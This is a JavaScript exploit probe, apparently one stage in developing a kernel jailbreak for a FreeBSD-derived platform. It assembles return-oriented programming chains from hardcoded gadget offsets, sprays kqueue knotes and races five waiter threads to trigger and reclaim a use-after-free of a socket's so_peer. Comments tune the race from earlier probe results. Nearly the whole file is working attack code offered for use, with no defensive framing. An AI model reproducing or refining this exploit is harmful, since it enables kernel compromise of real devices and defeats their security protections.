// probe115 — synchronized wide-window so_peer UAF with five waiters.
//
// probe111/114: hret=1 (the waiter was woken inside the window) but val=0.
// The free is real (soclose -> sorele -> sofree -> sodealloc) and the window
// is ~200 knotes long, so the remaining variable is CPU placement: a single
// waiter can be woken onto T1's CPU and cannot run until T1's write.
//
// This probe starts five waiter threads, each blocked on its own kqueue
// attached after the buffering knotes (so all five are at the SLIST head and
// walked first). The scheduler spreads the blocked threads over the allowed
// CPUs (9,11,13,14,15); when the knote loop activates them, at least one runs
// concurrently with T1, closes L and reclaims it before the stale write.
// Only the first close succeeds; the rest get EBADF and continue harmlessly.
//
// Signals: any val_i=0xa5 = the UAF write landed on that waiter's reclaim;
// hret_i = that waiter's kevent return; kret = last setup attach return.
const P115_IFINDEX = -1;
const P115_BUF = 200;
const P115_WAITERS = 5;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const NLC = b + 0x1d570;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const SOCK = b + 0x1bb10;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };

  const sv = m(16);
  write32(sv + 8, 0xffffffff);
  const ch = m(0x20);
  write16(ch + 8, -1);
  write16(ch + 10, 1);
  const scratch = m(8);
  const kret = m(8);
  const lenp = m(4);
  write32(lenp, 4);
  const evbuf = m(0x20);
  const ts = m(16);
  write64(ts, 0);
  write64(ts + 8, 1000000);
  const ts4 = m(16);
  write64(ts4, 0);
  write64(ts4 + 8, 4000000);
  const ts2 = m(16);
  write64(ts2, 0);
  write64(ts2 + 8, 2000000);
  const ts10 = m(16);
  write64(ts10, 0);
  write64(ts10 + 8, 10000000);

  // setup thread: P115_BUF buffering knotes; kret stores the last attach
  const st0 = m(0xb800);
  const H0 = st0 + 0x2000;
  const w0 = [];
  for (let i = 0; i < P115_BUF; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, sv, MOV_EDI,
      t.pop_rsi, ch, STORE_EDI,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
      KEVENT,
    );
  }
  w0.push(t.pop_rdi, kret, t.store_rax, t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);
  const pSetup = mkThread(st0, 0x2000);

  // hammer thread
  const st1 = m(0x800);
  const H1 = st1 + 0x400;
  emit(H1, [
    t.pop_rax, 134,
    t.pop_rdi, sv, MOV_EDI,
    t.pop_rsi, 2,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rsp, H1,
  ]);
  const pHammer = mkThread(st1, 0x400);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const sleep = (ptr, tag) => calls.push({ rax: 240, address: WRAP, args: [ptr, 0, 0, 0, 0, 0], tag });

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ address: NLC, args: [P115_IFINDEX, 0x20000024, sv, 12], tag: 'link24' });
  calls.push({ address: THR, args: [pSetup, 0x68], tag: 'thr_setup' });
  sleep(ts4, 'settle_setup');

  const waits = [];
  for (let i = 0; i < P115_WAITERS; i++) {
    const kqSlot = nextSlot();
    calls.push({ address: KQUEUE, args: [], tag: 'kq' + i });
    {
      const self = nextSlot();
      calls.push({
        raw: [
          t.pop_rdi, sv, MOV_EDI,
          t.pop_rsi, ch, STORE_EDI,
          t.pop_rdi, kqSlot, MOV_EDI,
          t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
          KEVENT,
          t.pop_rdi, self, t.store_rax,
        ],
        tag: 'att' + i,
      });
    }

    const st = m(0x800);
    const H = st + 0x400;
    const val = m(4);
    const hret = m(8);
    const scr = m(8);
    emit(H, [
      t.pop_rax, 363,
      t.pop_rdi, kqSlot, MOV_EDI,
      t.pop_rsi, 0, t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 1, t.pop_r9, 0,
      KEVENT,
      t.pop_rdi, hret, t.store_rax,

      t.pop_rax, 6,
      t.pop_rdi, sv + 4, MOV_EDI,
      t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
      WRAP,

      t.pop_rdi, 2, t.pop_rsi, 1, t.pop_rdx, 0,
      SOCK,
      t.pop_rdi, scr, t.store_rax,

      t.pop_rax, 240,
      t.pop_rdi, ts, t.pop_rsi, 0,
      WRAP,

      t.pop_rax, 118,
      t.pop_rdi, scr, MOV_EDI,
      t.pop_rsi, 0xffff, t.pop_rdx, 0x1007,
      t.pop_rcx, val, t.pop_r8, lenp, t.pop_r9, 0,
      WRAP,

      t.pop_rdi, 0, THR_EXIT,
    ]);
    waits.push({ p: mkThread(st, 0x400), val, hret });
  }

  for (let i = 0; i < waits.length; i++) {
    calls.push({ address: THR, args: [waits[i].p, 0x68], tag: 'thr_wait' + i });
  }
  sleep(ts2, 'settle_wait');
  calls.push({ address: THR, args: [pHammer, 0x68], tag: 'thr_hammer' });
  sleep(ts10, 'tail');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  const outputs = [{ tag: 'sv', addr: sv, length: 16 }, { tag: 'kret', addr: kret, length: 8 }];
  for (let i = 0; i < waits.length; i++) {
    outputs.push({ tag: 'val' + i, addr: waits[i].val, length: 4 });
    outputs.push({ tag: 'hret' + i, addr: waits[i].hret, length: 8 });
  }
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
